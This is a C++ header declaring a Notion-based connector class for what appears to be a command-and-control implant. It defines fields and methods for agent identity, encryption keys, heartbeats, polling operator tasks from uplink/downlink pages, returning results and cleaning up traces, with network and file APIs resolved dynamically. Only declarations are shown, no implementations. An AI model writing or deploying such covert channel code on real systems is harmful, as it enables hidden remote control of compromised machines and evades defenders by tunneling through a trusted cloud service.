#pragma once

#include <windows.h>
#include "Connector.h"

#define NOTION_DEBUG

// WinINet is resolved dynamically so a new protocol does not require a
// framework-wide wininet.h dependency or ApiLoader branch.
typedef LPVOID HINTERNET;
typedef WORD INTERNET_PORT;

#define INTERNET_OPEN_TYPE_PRECONFIG 0
#define INTERNET_SERVICE_HTTP 3
#define INTERNET_DEFAULT_HTTPS_PORT 443
#define INTERNET_FLAG_RELOAD 0x80000000
#define INTERNET_FLAG_NO_CACHE_WRITE 0x04000000
#define INTERNET_FLAG_SECURE 0x00800000
#define HTTP_QUERY_STATUS_CODE 19
#define HTTP_QUERY_RETRY_AFTER 36
#define HTTP_QUERY_FLAG_NUMBER 0x20000000

#ifndef GENERIC_READ
#define GENERIC_READ 0x80000000
#define GENERIC_WRITE 0x40000000
#define FILE_APPEND_DATA 0x00000004
#define FILE_SHARE_READ 0x00000001
#define CREATE_ALWAYS 2
#define OPEN_EXISTING 3
#define OPEN_ALWAYS 4
#define FILE_ATTRIBUTE_NORMAL 0x00000080
#define INVALID_FILE_SIZE 0xffffffff
#define INVALID_HANDLE_VALUE ((HANDLE)-1)
#endif

struct NOTION_HTTP_FUNCS {
    HINTERNET (WINAPI *InternetOpenA)(LPCSTR,DWORD,LPCSTR,LPCSTR,DWORD);
    HINTERNET (WINAPI *InternetConnectA)(HINTERNET,LPCSTR,INTERNET_PORT,LPCSTR,LPCSTR,DWORD,DWORD,DWORD_PTR);
    HINTERNET (WINAPI *HttpOpenRequestA)(HINTERNET,LPCSTR,LPCSTR,LPCSTR,LPCSTR,LPCSTR*,DWORD,DWORD_PTR);
    BOOL (WINAPI *HttpSendRequestA)(HINTERNET,LPCSTR,DWORD,LPVOID,DWORD);
    BOOL (WINAPI *HttpQueryInfoA)(HINTERNET,DWORD,LPVOID,LPDWORD,LPDWORD);
    BOOL (WINAPI *InternetReadFile)(HINTERNET,LPVOID,DWORD,LPDWORD);
    BOOL (WINAPI *InternetCloseHandle)(HINTERNET);
    HANDLE (WINAPI *CreateFileA)(LPCSTR,DWORD,DWORD,LPVOID,DWORD,DWORD,HANDLE);
    BOOL (WINAPI *ReadFile)(HANDLE,LPVOID,DWORD,LPDWORD,LPVOID);
    BOOL (WINAPI *WriteFile)(HANDLE,const void*,DWORD,LPDWORD,LPVOID);
    BOOL (WINAPI *CloseHandle)(HANDLE);
    BOOL (WINAPI *DeleteFileA)(LPCSTR);
    BOOL (WINAPI *MoveFileA)(LPCSTR,LPCSTR);
    DWORD (WINAPI *GetFileSize)(HANDLE,LPDWORD);
    BOOL (WINAPI *FreeLibrary)(HMODULE);
};

class ConnectorNotion : public Connector
{
private:
    NOTION_HTTP_FUNCS* http = NULL;
    HMODULE wininet = NULL;
    HMODULE kernel32 = NULL;
    CHAR* access_token = NULL;
    CHAR* listener_name = NULL;
    CHAR* encrypt_key = NULL;
    CHAR* agent_id_hex = NULL;
    CHAR* principal_id = NULL;
    CHAR* authorized_user_id = NULL;
    CHAR* root_page_id = NULL;
    CHAR* agent_page_id = NULL;
    CHAR* uplink_page_id = NULL;
    CHAR* downlink_page_id = NULL;
    BYTE* beat_data = NULL;
    ULONG beat_data_size = 0;
    BYTE* recv_buffer = NULL;
    ULONG recv_size_val = 0;
    BOOL connected = FALSE;
    ULONG generation = 0;
    ULONG poll_interval_sec = 5;
    ULONG recv_timeout_sec = 180;
    ULONG max_logical_bytes = 64 * 1024 * 1024;

    // One bounded in-flight task assembly. A different msg_id is deferred, never used to reset this state.
    CHAR*  chunk_msg_id = NULL;
    ULONG  chunk_total = 0;
    ULONG  chunk_count = 0;
    BYTE** chunk_parts = NULL;
    ULONG* chunk_part_sizes = NULL;
    CHAR** chunk_object_ids = NULL;
    ULONGLONG chunk_started_ms = 0;
    ULONGLONG chunk_payload_size = 0;
    CHAR* chunk_payload_hash = NULL;
    CHAR** pending_ack_ids = NULL;
    ULONG pending_ack_count = 0;

    CHAR* poll_cursor = NULL;
    CHAR* last_sent_msg_id = NULL;
    CHAR* heartbeat_object_id = NULL;
    CHAR* seen_ids[4096] = {};
    ULONG seen_count = 0;

    BOOL LoadHttpFunctions();
    BOOL HttpRequest(const CHAR* method, const CHAR* path, const CHAR* body, BYTE** response, ULONG* responseSize, DWORD* status);
    BOOL ResolveIdentity();
    BOOL DiscoverRoot();
    BOOL ResolveOrCreateAgentHierarchy();
    BOOL VerifyRoot(const CHAR* pageId);
    BOOL VerifyDirection(const CHAR* pageId, const CHAR* expectedTitle, const CHAR* direction);
    BOOL CreateChildPage(const CHAR* parentId, const CHAR* title, const CHAR* markerJson, CHAR** pageId);
    BOOL DoHandshake();
    BOOL AppendLogical(const CHAR* parentId, const CHAR* direction, const CHAR* creator, const CHAR* kind, const CHAR* correlation, const BYTE* data, ULONG size);
    BOOL AppendEnvelope(const CHAR* parentId, const CHAR* envelope, CHAR** objectId);
    BOOL PollTasks();
    BOOL SendHeartbeat();
    BOOL SendResult(const BYTE* data, ULONG size);
    BOOL DeleteBlock(const CHAR* blockId, BOOL durableDelivery);
    BOOL ListChildrenPage(const CHAR* parentId, const CHAR* cursor, BYTE** response, ULONG* responseSize, CHAR** nextCursor, BOOL* hasMore);
    BOOL AcceptTaskChunk(const CHAR* objectId, const CHAR* envelopeJson);
    BOOL HandleHandover(const CHAR* objectId, const CHAR* envelopeJson);
    BOOL IsSeen(const CHAR* objectId);
    void MarkSeen(const CHAR* objectId);
    void ResetChunkState();
    void ResetResolvedState();
    void FreeString(CHAR** value);
    CHAR* DupString(const CHAR* value);
    BOOL LoadCheckpoint();
    void SaveCheckpoint();
    void BestEffortCleanupHierarchy();
    void Debug(const CHAR* level, const CHAR* format, ...);

public:
    ConnectorNotion();
    ~ConnectorNotion();

    BOOL SetProfile(void* profile, BYTE* beat, ULONG beatSize) override;
    BOOL WaitForConnection() override;
    BOOL IsConnected() override;
    void Disconnect() override;
    void Exchange(BYTE* plainData, ULONG plainSize, BYTE* sessionKey) override;
    BYTE* RecvData() override;
    int RecvSize() override;
    void RecvClear() override;
    void Sleep(HANDLE wakeupEvent, ULONG workingSleep, ULONG sleepDelay, ULONG jitter, BOOL hasOutput) override;
    void CloseConnector() override;
};
